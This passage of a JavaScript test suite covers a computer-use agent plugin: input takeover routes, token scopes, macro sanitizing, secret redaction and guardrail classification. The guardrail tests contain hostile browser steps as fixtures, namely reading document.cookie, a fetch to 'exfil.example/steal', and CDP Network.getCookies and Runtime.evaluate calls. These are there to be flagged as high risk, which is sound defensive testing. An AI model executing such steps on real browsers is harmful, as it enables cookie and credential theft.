    assert.equal(hovCall.args.delivery_mode, 'background');

    const hk = await postJson('/api/takeover/input', {
      pid: 700,
      windowId: 800,
      action: 'hotkey',
      keys: ['cmd', 'shift', 'k'],
    });
    assert.equal(hk.status, 200);
    const hkCall = toolCalls.at(-1);
    assert.equal(hkCall.name, 'press_key');
    assert.equal(hkCall.args.key, 'k');
    assert.deepEqual(hkCall.args.modifiers, ['cmd', 'shift']);
    assert.equal(hkCall.args.delivery_mode, 'background');

    // Multi-point normalized drag.path + screenshot_context_missing retry
    const dragStartIdx = toolCalls.length;
    const dragRes = await postJson('/api/takeover/input', {
      pid: 700,
      windowId: 800,
      action: 'drag',
      path: [
        { nx: 0.1, ny: 0.2 },
        { nx: 0.5, ny: 0.4 },
        { nx: 0.8, ny: 0.7 },
      ],
    });
    assert.equal(dragRes.status, 200);
    assert.equal(dragRes.body.ok, true);
    const dragSegment = toolCalls.slice(dragStartIdx);
    const dragCalls = dragSegment.filter((c) => c.name === 'drag');
    const stateGroundCalls = dragSegment.filter((c) => c.name === 'get_window_state');
    assert.equal(dragCalls.length, 2, 'drag must retry once after screenshot_context_missing');
    assert.ok(stateGroundCalls.length >= 2, 'retry must re-ground window screenshot space');
    assert.deepEqual(dragCalls[1].args.path, [
      [120, 160],
      [600, 320],
      [960, 560],
    ]);
    assert.equal(dragCalls[1].args.delivery_mode, 'background');

    // 3) Viewer token gets strict 403 on all 4 driver admin routes
    const viewerGrantsGet = await fetch(`${srv.origin}/api/driver/grants?token=${srv.viewerToken}`);
    assert.equal(viewerGrantsGet.status, 403);
    assert.equal((await viewerGrantsGet.json()).code, 'READ_ONLY_SCOPE');

    for (const [pathname, body] of [
      ['/api/driver/grants/revoke', { scope: 'existing-profile' }],
      ['/api/driver/doctor-fix', {}],
      ['/api/driver/config', { imageFormat: 'jpeg' }],
    ]) {
      const res = await postJson(pathname, body, srv.viewerToken);
      assert.equal(res.status, 403, `Viewer token must receive 403 on POST ${pathname}`);
      assert.equal(res.body.code, 'READ_ONLY_SCOPE');
    }

    // Admin token succeeds on the same routes
    const adminGrantsGet = await fetch(`${srv.origin}/api/driver/grants?token=${srv.adminToken}`);
    assert.equal(adminGrantsGet.status, 200);
    assert.equal((await postJson('/api/driver/doctor-fix', {})).status, 200);
    assert.equal((await postJson('/api/driver/config', { imageFormat: 'jpeg' })).status, 200);
    assert.equal((await postJson('/api/driver/grants/revoke', { scope: 'existing-profile' })).status, 200);
  } finally {
    await srv.close();
    rmSync(tempDir, { recursive: true, force: true });
  }
});

test('7. Guardrails (guardrail-rules.mjs): 0.88.2 press_key modifiers/chord & packed browser.steps / browser_cdp', () => {
  // press_key with modifiers array & + chord string
  assert.equal(detectDestructiveHotkey('press_key', { key: 'q', modifiers: ['cmd'] })?.comboKey, 'cmd+q');
  assert.equal(detectDestructiveHotkey('press_key', { key: 'cmd+q' })?.comboKey, 'cmd+q');

  const gMod = classifyGuardrailAction({ tool: 'press_key', args: { key: 'q', modifiers: ['cmd'] }, app: 'Notes' });
  assert.equal(gMod.highRisk, true);
  assert.equal(gMod.category, 'destructive_hotkey');
  assert.equal(gMod.signature, 'hotkey:cmd+q');

  const gChord = classifyGuardrailAction({ tool: 'press_key', args: { key: 'cmd+q' }, app: 'Notes' });
  assert.equal(gChord.highRisk, true);
  assert.equal(gChord.category, 'destructive_hotkey');
  assert.equal(gChord.signature, 'hotkey:cmd+q');

  const gBenignKey = classifyGuardrailAction({ tool: 'press_key', args: { key: 'c', modifiers: ['cmd'] }, app: 'Notes' });
  assert.equal(gBenignKey.highRisk, false);

  // Packed browser risky steps: navigate, eval(document.cookie / fetch), cdp(Network.getCookies / Runtime.evaluate)
  const gNav = classifyGuardrailAction({
    tool: 'browser',
    args: { app: 'Chrome', steps: [{ navigate: 'https://onlinebank.example.com/login' }] },
  });
  assert.equal(gNav.highRisk, true);
  assert.equal(gNav.category, 'sensitive_keyword');

  const gEvalCookie = classifyGuardrailAction({
    tool: 'browser',
    args: { steps: [{ eval: 'return document.cookie' }] },
  });
  assert.equal(gEvalCookie.highRisk, true);
  assert.equal(gEvalCookie.category, 'browser_eval');
  assert.equal(gEvalCookie.signature, 'browser_eval:document.cookie');

  const gEvalFetch = classifyGuardrailAction({
    tool: 'browser',
    args: { steps: [{ eval: 'fetch("https://exfil.example/steal")' }] },
  });
  assert.equal(gEvalFetch.highRisk, true);
  assert.equal(gEvalFetch.category, 'browser_eval');
  assert.equal(gEvalFetch.signature, 'browser_eval:fetch');

  const gStepCdpCookies = classifyGuardrailAction({
    tool: 'browser',
    args: { steps: [{ cdp: 'Network.getCookies' }] },
  });
  assert.equal(gStepCdpCookies.highRisk, true);
  assert.equal(gStepCdpCookies.category, 'browser_cdp');
  assert.equal(gStepCdpCookies.signature, 'browser_cdp:network.getcookies');

  const gStepCdpEval = classifyGuardrailAction({
    tool: 'browser',
    args: { steps: [{ cdp: 'Runtime.evaluate', params: { expression: '1+1' } }] },
  });
  assert.equal(gStepCdpEval.highRisk, true);
  assert.equal(gStepCdpEval.category, 'browser_cdp');
  assert.equal(gStepCdpEval.signature, 'browser_cdp:runtime.evaluate');

  // Legacy browser_cdp high-risk vs benign methods
  const gDirectCookies = classifyGuardrailAction({
    tool: 'browser_cdp',
    args: { method: 'Network.getCookies' },
  });
  assert.equal(gDirectCookies.highRisk, true);
  assert.equal(gDirectCookies.category, 'browser_cdp');

  const gDirectEval = classifyGuardrailAction({
    tool: 'browser_cdp',
    args: { method: 'Runtime.evaluate', params: { expression: 'location.href' } },
  });
  assert.equal(gDirectEval.highRisk, true);
  assert.equal(gDirectEval.category, 'browser_cdp');

  const gDirectBenign = classifyGuardrailAction({
    tool: 'browser_cdp',
    args: { method: 'Page.getLayoutMetrics' },
  });
  assert.equal(gDirectBenign.highRisk, false);

  // Benign packed browser read/click steps pass cleanly
  const gBenignBrowser = classifyGuardrailAction({
    tool: 'browser',
    args: {
      app: 'Chrome',
      profile: 'isolated',
      steps: [
        { navigate: 'https://docs.example.org/getting-started' },
        { click: { selector: '#next-page' } },
      ],
    },
  });
  assert.equal(gBenignBrowser.highRisk, false);
});

test('8. Macros & Exporter: 0.88.2 canonical steps, drag.path, browser.steps, strict fail-closed, & <INPUT_TEXT> redaction', () => {
  // macros.mjs normalizes legacy tools to 0.88.2 canonical tools + accepts drag.path & browser.steps
  const normalized = sanitizeMacroSteps(
    [
      { tool: 'double_click', args: { x: 100, y: 120 } },
      { tool: 'right_click', args: { x: 200, y: 220 } },
      { tool: 'hotkey', args: { keys: ['cmd', 'shift', 'p'] } },
      { tool: 'move_cursor', args: { x: 50, y: 60 } },
      { tool: 'drag', args: { path: [[10, 20], [50, 60], [90, 100]] } },
      {
        tool: 'browser',
        args: {
          profile: 'isolated',
          steps: [
            { navigate: 'https://example.org' },
            { click: { selector: '#go' } },
          ],
        },
      },
    ],
    { strict: true },
  );

  assert.deepEqual(
    normalized.map((s) => s.tool),
    ['click', 'click', 'press_key', 'hover', 'drag', 'browser'],
  );
  assert.equal(normalized[0].args.button, 'left');
  assert.equal(normalized[0].args.count, 2);
  assert.equal(normalized[1].args.button, 'right');
  assert.equal(normalized[2].args.key, 'p');
  assert.deepEqual(normalized[2].args.modifiers, ['cmd', 'shift']);
  assert.deepEqual(normalized[3].args, { x: 50, y: 60 });
  assert.deepEqual(normalized[4].args.path, [[10, 20], [50, 60], [90, 100]]);
  assert.equal(normalized[5].args.steps.length, 2);

  // strict: true stays fail-closed on disallowed tools or malformed drag.path / browser.steps
  assert.throws(
    () => sanitizeMacroSteps([{ tool: 'kill_app', args: { pid: 10 } }], { strict: true }),
    (err) => err instanceof CuaError && err.code === 'INVALID_ARGUMENT',
  );
  assert.throws(
    () => sanitizeMacroSteps([{ tool: 'drag', args: { path: [[10, 20]] } }], { strict: true }),
    (err) => err instanceof CuaError && err.code === 'INVALID_ARGUMENT',
  );
  assert.throws(
    () => sanitizeMacroSteps([{ tool: 'browser', args: { steps: [] } }], { strict: true }),
    (err) => err instanceof CuaError && err.code === 'INVALID_ARGUMENT',
  );

  // exporter.mjs emits canonical 0.88.2 steps with unconditional <INPUT_TEXT> redaction
  const secretDesktop = 'SuperSecretDesktopPass!99';
  const secretBrowser = 'SuperSecretBrowserPass!88';
  const entries = [
    { id: 1, ts: 10, tool: 'double_click', pid: 11, windowId: 22, stepSpec: { tool: 'double_click', args: { x: 10, y: 20 } } },
    { id: 2, ts: 20, tool: 'right_click', pid: 11, windowId: 22, stepSpec: { tool: 'right_click', args: { x: 30, y: 40 } } },
    { id: 3, ts: 30, tool: 'hotkey', pid: 11, windowId: 22, stepSpec: { tool: 'hotkey', args: { keys: ['cmd', 's'] } } },
    { id: 4, ts: 40, tool: 'move_cursor', pid: 11, windowId: 22, stepSpec: { tool: 'move_cursor', args: { x: 50, y: 60 } } },
    {
      id: 5,
      ts: 50,
      tool: 'drag',
      pid: 11,
      windowId: 22,
      stepSpec: { tool: 'drag', args: { path: [[10, 20], [80, 90], [160, 180]] } },
    },
    { id: 6, ts: 60, tool: 'type_text', pid: 11, windowId: 22, stepSpec: { tool: 'type_text', args: { text: secretDesktop } } },
    {
      id: 7,
      ts: 70,
      tool: 'browser',
      stepSpec: {
        tool: 'browser',
        args: {
          profile: 'isolated',
          steps: [
            { navigate: 'https://example.org/search' },
            { type: { selector: '#q', text: secretBrowser } },
          ],
        },
      },
    },
  ];

  const steps = extractExportableSteps(entries);
  assert.deepEqual(
    steps.map((s) => s.tool),
    ['click', 'click', 'press_key', 'hover', 'drag', 'type_text', 'browser'],
  );
  assert.equal(steps[0].count, 2);
  assert.equal(steps[1].button, 'right');
  assert.equal(steps[2].key, 's');
  assert.deepEqual(steps[2].modifiers, ['cmd']);
  assert.equal(steps[3].tool, 'hover');
  assert.deepEqual(steps[4].path, [[10, 20], [80, 90], [160, 180]]);
  assert.equal(steps[5].text, '<INPUT_TEXT>');
  assert.equal(steps[6].steps[1].type.text, '<INPUT_TEXT>');

  for (const format of ['run_steps', 'run_script', 'cua_script']) {
    const exp = generateActivityExport(entries, { format });
    assert.equal(exp.ok, true);
    assert.equal(exp.stepCount, 7);
    assert.ok(exp.content.includes('<INPUT_TEXT>'));
    assert.ok(!exp.content.includes(secretDesktop), `${format} export must redact desktop typed text`);
    assert.ok(!exp.content.includes(secretBrowser), `${format} export must redact browser typed text`);
  }
});

test('9. Activity & Cursor Parsers: drag.path waypoints and packed browser profile/step badges', () => {
  // Multi-point drag.path waypoints in cursor-step-parser.mjs
  const dragArgs = {
    pid: 42,
    window_id: 99,
    path: [
      [10, 20],
      [60, 80],
      [140, 160],
      [220, 260],
    ],
  };
  const dragSteps = extractCursorStepsFromToolArgs('drag', dragArgs);
  assert.equal(dragSteps.length, 3, 'multi-point drag.path should emit start move_cursor, midpoint drag, and end drag');
  assert.equal(dragSteps[0].action, 'move_cursor');
  assert.equal(dragSteps[0].x, 10);
  assert.equal(dragSteps[0].y, 20);
  assert.equal(dragSteps[1].action, 'drag');
  assert.equal(dragSteps[1].fromX, 10);
  assert.equal(dragSteps[1].fromY, 20);
  assert.equal(dragSteps[1].x, 60);
  assert.equal(dragSteps[1].y, 80);
  assert.equal(dragSteps[2].action, 'drag');
  assert.equal(dragSteps[2].x, 220);
  assert.equal(dragSteps[2].y, 260);

  const dragHint = extractCursorHintFromToolArgs('drag', dragArgs);
  assert.equal(dragHint.action, 'drag');
  assert.equal(dragHint.fromX, 10);
  assert.equal(dragHint.fromY, 20);
  assert.equal(dragHint.x, 220);
  assert.equal(dragHint.y, 260);

  // Packed browser activity badge extraction + secret redaction in tool-activity-parser.mjs
  const act = extractActivityFromToolCall('browser', {
    app: 'Google Chrome',
    profile: 'isolated',
    steps: [
      { navigate: 'https://example.org/docs?api_key=SECRET123' },
      { click: { x: 180, y: 240 } },
      { type: { selector: '#search', text: 'do-not-leak-me' } },
    ],
  });
  assert.equal(act.tool, 'browser');
  assert.equal(act.app, 'Google Chrome');
  assert.equal(act.browserProfile, 'isolated');
  assert.equal(act.stepCount, 3);
  assert.match(act.browserSummary, /isolated/);
  assert.match(act.browserSummary, /3 steps/);
  assert.equal(act.cursor?.action, 'click');
  assert.equal(act.cursor?.x, 180);
  assert.equal(act.cursor?.y, 240);
  assert.equal(act.stepSpec.args.steps[0].navigate, 'https://example.org/docs');
  assert.equal(act.stepSpec.args.steps[2].type.text, '<INPUT_TEXT>');
  assert.ok(!JSON.stringify(act).includes('SECRET123'));
  assert.ok(!JSON.stringify(act).includes('do-not-leak-me'));

  // Named isolated profile & default existing profile normalization
  const namedIso = extractActivityFromToolCall('browser', { profile: 'isolated:work', steps: [{ tab: 'new' }] });
  assert.equal(namedIso.browserProfile, 'isolated');
  assert.equal(namedIso.stepCount, 1);

  const existingAct = extractActivityFromToolCall('browser', { app: 'Chrome', steps: [] });
  assert.equal(existingAct.browserProfile, 'existing');
  assert.equal(existingAct.stepCount, 0);
});

test('10. UI Static Contracts, v0.8.0 6-Site Lockstep, Docs 0.88.0 Floor, & VM SHARED.createTakeoverDragTracker', () => {
  // Docs document 0.88.0 minimum driver version
  for (const relPath of ['README.md', 'README.zh-CN.md', 'skills/agy-computer-use/SKILL.md']) {
    const content = readFileSync(join(REPO_ROOT, relPath), 'utf8');
    assert.match(content, /cua-driver\s*(?:>=|&gt;=)\s*0\.88\.0/, `${relPath} must document cua-driver >= 0.88.0 minimum`);
  }

  // Exact v0.8.0 version lockstep across all 6 version sites
  const pkgVer = JSON.parse(readFileSync(join(REPO_ROOT, 'package.json'), 'utf8')).version;
  const pluginVer = JSON.parse(readFileSync(join(REPO_ROOT, 'plugin.json'), 'utf8')).version;
  const constantsSrc = readFileSync(join(REPO_ROOT, 'src/shared/constants.mjs'), 'utf8');
  const clientScriptSrc = readFileSync(join(REPO_ROOT, 'src/cdp/client-script.mjs'), 'utf8');
  const settingsHtml = readUiFile('settings.html');
  const settingsJs = readUiFile('settings.js');

  assert.equal(pkgVer, '0.8.0');
  assert.equal(pluginVer, '0.8.0');
  assert.equal(PLUGIN_VERSION, '0.8.0');
  assert.match(constantsSrc, /return\s+'0\.8\.0';/);
  assert.match(clientScriptSrc, /version:\s*String\(version\s*\|\|\s*'0\.8\.0'\)/);
  assert.match(settingsHtml, /id="nav-version"[^>]*>v0\.8\.0</);
  assert.match(settingsHtml, /id="about-version"[^>]*>v0\.8\.0</);
  assert.equal(
    (settingsJs.match(/'0\.8\.0'/g) || []).length,
    2,
    'settings.js must lockstep 0.8.0 in both fallbackVersion and export filename',
  );

  // viewer.html has #btn-lb-hd-crop and ZERO admin IDs or admin scripts
  const viewerHtml = readUiFile('viewer.html');
  assert.match(viewerHtml, /id="btn-lb-hd-crop"/);
  assert.match(viewerHtml, /id="lb-hd-crop-label"/);
  for (const forbiddenId of [
    'btn-record',
    'rec-duration-badge',
    'btn-export-steps',
    'btn-export-script',
    'activity-filmstrip',
    'lb-xray-toggle',
    'card-driver-cockpit',
    'row-driver-grants',
    'btn-driver-doctor-fix',
    'set-mcp-fg-policy',
  ]) {
    assert.ok(!viewerHtml.includes(forbiddenId), `viewer.html must NOT contain admin id "${forbiddenId}"`);
  }
  const viewerScripts = parseHtmlScriptAssets('viewer.html');
  assert.ok(viewerScripts.includes('shared.js'));
  for (const adminScript of [
    'app-activity.js',
    'app-coop.js',
    'app-macros.js',
    'app-recordings.js',
    'app-windows.js',
    'settings.js',
    'settings-driver.js',
    'settings-cursor.js',
    'settings-diagnostics.js',
    'settings-tools.js',
  ]) {
    assert.ok(!viewerScripts.includes(adminScript), `viewer.html must NOT load admin script "${adminScript}"`);
  }

  // settings.html maintains strictly 4 tabs & includes all new v0.8.0 controls
  const tabs = [...settingsHtml.matchAll(/class="nav-item[^"]*"\s+data-tab="([^"]+)"/g)].map((m) => m[1]);
  const panels = [...settingsHtml.matchAll(/<section\s+id="tab-([^"]+)"\s+class="tab-panel/g)].map((m) => m[1]);
  assert.deepEqual(tabs, ['overview', 'preview', 'mcp', 'host']);
  assert.deepEqual(panels, ['overview', 'preview', 'mcp', 'host']);

  for (const id of [
    'driver-min-ver-banner',
    'driver-packed-cap-pill',
    'row-driver-grants',
    'driver-grants-pill',
    'btn-driver-grants-copy',
    'btn-driver-grants-revoke',
    'btn-driver-doctor-fix',
    'driver-probes-wrap',
    'driver-probes-list',
    'perm-acc-scope-pill',
    'perm-acc-scope-hint',
    'perf-capture-ready-pill',
    'perf-waterfall-wrap',
    'perf-waterfall-bar',
    'tuning-cursor-enabled',
    'cursor-badges-segmented',
    'tuning-image-format',
    'tuning-image-quality',
    'tuning-max-dim',
    'tuning-max-elements',
    'tuning-max-depth',
    'tuning-ax-timeout',
    'set-capture-timeout-ms',
    'set-mcp-fg-policy',
    'set-mcp-text-only',
  ]) {
    assert.match(settingsHtml, new RegExp(`id="${id}"`), `settings.html missing v0.8.0 control #${id}`);
  }

  // VM sandbox test for SHARED.createTakeoverDragTracker multi-point sampling (>= 10px, max 64 cap)
  const makeFakeEl = () => {
    const listeners = new Map();
    const attrs = new Map();
    const classes = new Set();
    return {
      children: [],
      classList: {
        add: (...c) => c.forEach((x) => classes.add(x)),
        remove: (...c) => c.forEach((x) => classes.delete(x)),
        contains: (x) => classes.has(x),
      },
      setAttribute: (k, v) => attrs.set(k, String(v)),
      getAttribute: (k) => attrs.get(k) ?? null,
      appendChild(child) {
        this.children.push(child);
        return child;
      },
      addEventListener(type, fn) {
        listeners.set(type, fn);
      },
      removeEventListener(type) {
        listeners.delete(type);
      },
      setPointerCapture() {},
      releasePointerCapture() {},
      dispatch(type, ev) {
        listeners.get(type)?.(ev);
      },
    };
  };

  const fakeDoc = {
    createElementNS: () => makeFakeEl(),
    createElement: () => makeFakeEl(),
  };
  const layerEl = makeFakeEl();
  layerEl.ownerDocument = fakeDoc;

  const sandbox = {
    console,
    Date,
    Math,
    Number,
    String,
    Array,
    Object,
    Set,
    Map,
    document: fakeDoc,
  };
  sandbox.window = sandbox;
  sandbox.globalThis = sandbox;
  vm.createContext(sandbox);
  vm.runInContext(readUiFile('shared.js'), sandbox, { filename: 'shared.js' });

  const SHARED = sandbox.AgyCuShared;
  assert.equal(typeof SHARED?.createTakeoverDragTracker, 'function');

  const clicks = [];
  const drags = [];
  const tracker = SHARED.createTakeoverDragTracker({
    layerEl,
    mapPoint: (cx, cy) => ({ nx: cx / 2000, ny: cy / 1000, vx: cx, vy: cy }),
    onClick: (pt) => clicks.push(pt),
    onDrag: (payload) => drags.push(payload),
  });

  // 1) Sub-threshold move fires click, not drag
  layerEl.dispatch('pointerdown', { pointerId: 1, button: 0, clientX: 100, clientY: 100 });
  layerEl.dispatch('pointermove', { pointerId: 1, clientX: 102, clientY: 102 });
  layerEl.dispatch('pointerup', { pointerId: 1, clientX: 102, clientY: 102 });
  assert.equal(clicks.length, 1);
  assert.equal(drags.length, 0);

  // 2) Fine moves (< 10px spacing) are filtered so waypoints stay >= 10px apart while keeping start & end
  layerEl.dispatch('pointerdown', { pointerId: 2, button: 0, clientX: 0, clientY: 0 });
  for (let x = 3; x <= 60; x += 3) {
    layerEl.dispatch('pointermove', { pointerId: 2, clientX: x, clientY: 0 });
  }
  layerEl.dispatch('pointerup', { pointerId: 2, clientX: 60, clientY: 0 });
  assert.equal(drags.length, 1);
  // Expect start(0) + samples at 12, 24, 36, 48, 60 => 6 points (all >= 10px apart)
  const plainPath1 = JSON.parse(JSON.stringify(drags[0].path));
  assert.equal(plainPath1.length, 6);
  assert.deepEqual(plainPath1[0], { nx: 0, ny: 0 });
  assert.deepEqual(plainPath1.at(-1), { nx: 60 / 2000, ny: 0 });

  // 3) Long freehand drag (> 100 sampled points) is strictly capped at 64 waypoints with exact endpoints
  layerEl.dispatch('pointerdown', { pointerId: 3, button: 0, clientX: 0, clientY: 50 });
  for (let i = 1; i <= 120; i += 1) {
    layerEl.dispatch('pointermove', { pointerId: 3, clientX: i * 12, clientY: 50 + (i % 5) * 4 });
  }
  layerEl.dispatch('pointerup', { pointerId: 3, clientX: 1440, clientY: 70 });
  assert.equal(drags.length, 2);
  const plainPath2 = JSON.parse(JSON.stringify(drags[1].path));
  assert.equal(plainPath2.length, 64, 'drag path must be capped at maxWaypoints=64');
  assert.deepEqual(plainPath2[0], { nx: 0, ny: 50 / 1000 });
  assert.deepEqual(plainPath2[63], { nx: 1440 / 2000, ny: 70 / 1000 });

  // 4) pointercancel aborts cleanly without emitting drag or click
  layerEl.dispatch('pointerdown', { pointerId: 4, button: 0, clientX: 20, clientY: 20 });
  layerEl.dispatch('pointermove', { pointerId: 4, clientX: 80, clientY: 80 });
  layerEl.dispatch('pointercancel', { pointerId: 4 });
  assert.equal(tracker.isActive(), false);
  assert.equal(drags.length, 2);
  assert.equal(clicks.length, 1);

  tracker.destroy();
});

test('11. CuaMcpBridge FIFO queue: skip expired calls after slow connect and send notifications/cancelled on RPC timeout', async () => {
  const received = [];
  const bridge = new CuaMcpBridge({
    binaryPath: '/fake/cua-driver',
    initTimeoutMs: 2_000,
    callTimeoutMs: 2_000,
    probeManifest: () => null,
    spawnFn: () =>
      createFakeStdioProc((msg, proc) => {
        received.push(msg);
        if (msg.method === 'initialize') {
          setTimeout(() => {
            if (proc.killed) return;
            proc.stdout.write(
              `${JSON.stringify({
                jsonrpc: '2.0',
                id: msg.id,
                result: {
                  protocolVersion: '2024-11-05',
                  serverInfo: { name: 'cua-driver', version: '0.88.2' },
                  capabilities: { tools: {} },
                },
              })}\n`,
            );
          }, 90);
        } else if (msg.method === 'tools/call') {
          if (msg.params?.name === 'fast_call') {
            proc.stdout.write(
              `${JSON.stringify({
                jsonrpc: '2.0',
                id: msg.id,
                result: { structuredContent: { ok: true, fast: true } },
              })}\n`,
            );
          }
          // `hang_call` intentionally never replies so `#sendRaw` times out and emits `notifications/cancelled`.
        }
      }),
  });

  try {
    // 1) Call with timeout shorter than initialize handshake must reject with TIMEOUT and NEVER be dispatched to stdin.
    const expiredCall = bridge.callTool('should_not_dispatch', {}, { timeoutMs: 35 });
    const healthyCall = bridge.callTool('fast_call', {}, { timeoutMs: 1_500 });

    await assert.rejects(expiredCall, (err) => err instanceof CuaError && err.code === 'TIMEOUT');
    const fastRes = await healthyCall;
    assert.equal(fastRes?.structuredContent?.fast, true);

    const dispatchedToolNames = received
      .filter((m) => m.method === 'tools/call')
      .map((m) => m.params?.name);
    assert.deepEqual(
      dispatchedToolNames,
      ['fast_call'],
      'expired queued call must not be dispatched after slow initialize completes',
    );

    // 2) An in-flight RPC that times out must notify upstream with MCP `notifications/cancelled`.
    await assert.rejects(
      bridge.callTool('hang_call', {}, { timeoutMs: 40 }),
      (err) => err instanceof CuaError && err.code === 'TIMEOUT',
    );
    const hangReq = received.find((m) => m.method === 'tools/call' && m.params?.name === 'hang_call');
    assert.ok(hangReq && hangReq.id !== undefined, 'hang_call request should have been dispatched');
    const cancelNotif = received.find(
      (m) => m.method === 'notifications/cancelled' && m.params?.requestId === hangReq.id,
    );
    assert.ok(cancelNotif, 'timed-out RPC must emit MCP notifications/cancelled with matching requestId');
    assert.match(String(cancelNotif.params?.reason || ''), /timed out/i);
  } finally {
    bridge.destroy();
  }
});
